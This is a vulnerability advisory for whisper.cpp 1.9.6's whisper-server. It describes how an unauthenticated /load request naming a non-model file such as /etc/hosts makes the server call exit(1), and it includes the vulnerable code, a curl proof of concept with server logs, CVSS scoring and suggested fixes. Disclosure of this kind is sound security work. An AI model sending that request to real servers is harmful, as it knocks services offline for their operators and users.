# whisper.cpp 1.9.6 whisper-server `/load` unauthenticated arbitrary local file load leads to process termination (`exit(1)`)

**Affected version:** whisper.cpp v1.9.6, commit `c331e9ca30b539cb5104150cabd654b6d6cd011c`
**Affected component:** `examples/server/server.cpp` (lines 1186-1227), `whisper-server`
**Attack vector:** Remote, unauthenticated, single HTTP request
**CWE:** CWE-73 (External Control of File Name or Path), CWE-754 (Improper Check for Unusual or Exceptional Conditions); exposure factor CWE-306 (Missing Authentication for Critical Function)
**CVSS v3.1:** 7.5 High — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`

## Summary

The `/load` endpoint accepts an arbitrary local filesystem path in the `model` multipart field without authentication or a path allowlist. It only checks whether the file exists (`is_file_exist()`), then frees the currently loaded model and calls `whisper_init_from_file_with_params()`. When the file is not a valid GGML model, initialization returns `nullptr` and the handler terminates the entire server process with `exit(1)`. Any existing non-GGML file readable by the server process (for example `/etc/hosts`) is sufficient to permanently stop the service with one unauthenticated request.

## Root Cause

`examples/server/server.cpp`:

```cpp
1186 svr->Post(sparams.request_path + "/load", [&](const Request &req, Response &res){
1187     std::lock_guard<std::mutex> lock(whisper_mutex);
...
1197     std::string model = req.get_file_value("model").content;
1198     if (!is_file_exist(model.c_str())) { ... return 400; }
...
1208     whisper_free(ctx);
1211     ctx = whisper_init_from_file_with_params(model.c_str(), cparams);
1214     // TODO perhaps load prior model here instead of exit
1215     if (ctx == nullptr) {
1216         fprintf(stderr, "error: model init  failed, no model loaded must exit\n");
1217         exit(1);
1218     }
```

There is no authentication on `/load` (v1.9.6 has no `--api-key` option; see #4197 and #4257), no path or extension allowlist, and no attempt to preserve the active `ctx` on load failure. CORS is `Access-Control-Allow-Origin: *` (`server.cpp:744`), so an arbitrary web page can also trigger the endpoint cross-origin.

## Proof of Concept

Build and start v1.9.6 (`c331e9c`) in Release mode:

```sh
cmake -B build -DCMAKE_BUILD_TYPE=Release -DWHISPER_BUILD_SERVER=ON
cmake --build build --target whisper-server -j
./build/bin/whisper-server --host 127.0.0.1 --port 18081 -m models/for-tests-ggml-tiny.bin
```

Normal load succeeds:

```sh
curl http://127.0.0.1:18081/load -F "model=models/for-tests-ggml-tiny.bin"
# Load was successful! (HTTP 200)
```

Single unauthenticated request to kill the process:

```sh
curl http://127.0.0.1:18081/load -F "model=/etc/hosts"
# curl: (52) Empty reply from server
```

Server log:

```text
whisper_init_from_file_with_params_no_state: loading model from '/etc/hosts'
whisper_model_load: invalid model data (bad magic)
whisper_init_with_params_no_state: failed to load model
error: model init  failed, no model loaded must exit
```

The parent process has exited (`waitpid` status 1) and the health endpoint is no longer reachable:

```sh
curl http://127.0.0.1:18081/health
# curl: (7) Failed to connect to 127.0.0.1 port 18081
```

## Impact

Remote unauthenticated denial of service: a single request permanently terminates `whisper-server`, requiring manual restart. The active model context is freed before the replacement is validated, so even a failed load destroys the running model. The impact is limited to availability; no information disclosure is claimed.

**CVSS v3.1 scoring rationale:** `AV:N` (network-reachable HTTP endpoint), `AC:L` (no special conditions), `PR:N` (no authentication), `UI:N` (no user interaction), `S:U` (impact confined to the server component), `C:N/I:N` (no confidentiality or integrity impact), `A:H` (complete loss of availability until restart) = **7.5 High**.

## Suggested Fix

1. Restrict `model` to a configured model directory allowlist and reject paths outside it.
2. Load into a temporary context first; only call `whisper_free(ctx)` and swap after initialization succeeds.
3. Return HTTP 4xx/5xx on failure instead of calling `exit(1)`.
4. Add authentication to `/load` (and other state-changing endpoints).

I used AI tooling to help format this report; the vulnerability discovery, reproduction and analysis are my own.
Reported by Xinyu.Su (Information Engineering University, Zhengzhou, China).
